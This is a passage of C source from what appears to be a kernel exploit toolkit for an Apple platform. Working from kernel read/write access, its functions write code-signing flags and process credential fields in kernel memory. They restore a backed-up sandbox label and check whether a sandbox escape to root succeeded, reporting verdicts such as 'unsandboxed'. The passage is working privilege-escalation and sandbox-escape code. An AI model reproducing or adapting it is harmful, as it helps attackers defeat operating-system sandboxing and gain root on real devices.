                  ids_landed ? "" : "(ids unchanged - the escape came from the label)");
    return 0;
}

int sword_post_restore_self(char *report, size_t report_size)
{
    if (!report || report_size == 0) {
        return -1;
    }
    report[0] = '\0';

    if (!g_have_post_backup && !g_self_label) {
        report_append(report, report_size, "No post-KRW backup is active.\n");
        return -1;
    }

    if (g_post_unsandboxed && g_self_label) {
        restore_label(report, report_size);
    }
    if (g_csflags_backup_valid) {
        sword_write32_obj(g_csflags_owner + g_csflags_offset, g_csflags_backup,
                          g_csflags_owner, g_csflags_span);
        g_csflags_backup_valid = 0;
    }
    restore_ucred_fields(report, report_size);
    g_have_post_backup = 0;
    g_proc_svuid_written = 0;
    g_proc_svgid_written = 0;
    g_post_unsandboxed = 0;

    report_append(report, report_size, "Restore requested: uid=%u gid=%u /var=%s\n",
                  getuid(), getgid(), can_list_var() ? "readable" : "denied");
    return 0;
}

int sword_post_verify_self(char *report, size_t report_size)
{
    if (!report || report_size == 0) {
        return -1;
    }
    report[0] = '\0';

    int root_ids = getuid() == 0 && geteuid() == 0 && getgid() == 0 &&
                   getegid() == 0;
    int var_read = can_list_var();
    int var_write = can_write_var_tmp();
    int platform = have_current_cs_platform_binary();

    report_append(report, report_size,
                  "uid=%u euid=%u gid=%u egid=%u\nroot ids: %s\n"
                  "/var list: %s\n/var/tmp create+write: %s\n"
                  "CS_PLATFORM_BINARY: %s\n", getuid(), geteuid(), getgid(),
                  getegid(), root_ids ? "yes" : "no", var_read ? "yes" : "no",
                  var_write ? "yes" : "no", platform ? "yes" : "no");

    int ucred_found = 0;
    int label_clear = 0;
    uint64_t ucred = 0, label = 0;
    if (locate_self_credential(&ucred, &label, NULL, report, report_size) == 0) {
        ucred_found = 1;
        uint64_t slot = 0;
        if (sword_mac_label_get_bounded(label, 1, &slot) == 0) {
            label_clear = slot == (uint64_t)-1;
            report_append(report, report_size,
                          "sandbox label slot 1: %#llx (%s)\n",
                          (unsigned long long)slot,
                          label_clear ? "cleared" : "not cleared");
        } else {
            report_append(report, report_size,
                          "sandbox label slot 1: unavailable (read failed)\n");
        }
    } else {
        report_append(report, report_size,
                      "Kernel credential/label check unavailable.\n");
    }

    int flags = 0;
    if (ucred_found) flags |= SWORD_VERIFY_UCRED_FOUND;
    if (root_ids) flags |= SWORD_VERIFY_ROOT_IDS;
    if (var_read) flags |= SWORD_VERIFY_VAR_READ;
    if (var_write) flags |= SWORD_VERIFY_VAR_WRITE;
    if (label_clear) flags |= SWORD_VERIFY_LABEL_CLEAR;

    if (root_ids && var_read && var_write && label_clear) {
        report_append(report, report_size,
                      "VERDICT: unsandboxed - root ids, filesystem access and "
                      "the sandbox MAC label all confirm the escape.\n");
    } else if (root_ids && var_read && var_write) {
        report_append(report, report_size,
                      "VERDICT: escape confirmed by uid/gid and filesystem "
                      "access; the kernel label readback did not match this "
                      "build's method.\n");
    } else if (root_ids && !var_read) {
        report_append(report, report_size,
                      "VERDICT: partial - root ids achieved but /var is still "
                      "denied, so the sandbox profile is the remaining gate.\n");
    } else if (!root_ids && !var_read && !var_write) {
        report_append(report, report_size,
                      "VERDICT: still sandboxed (uid/gid and filesystem checks "
                      "did not change).\n");
    } else {
        report_append(report, report_size,
                      "VERDICT: partial or unexpected state; do not treat this "
                      "as a verified unsandbox.\n");
    }
    return flags;
}
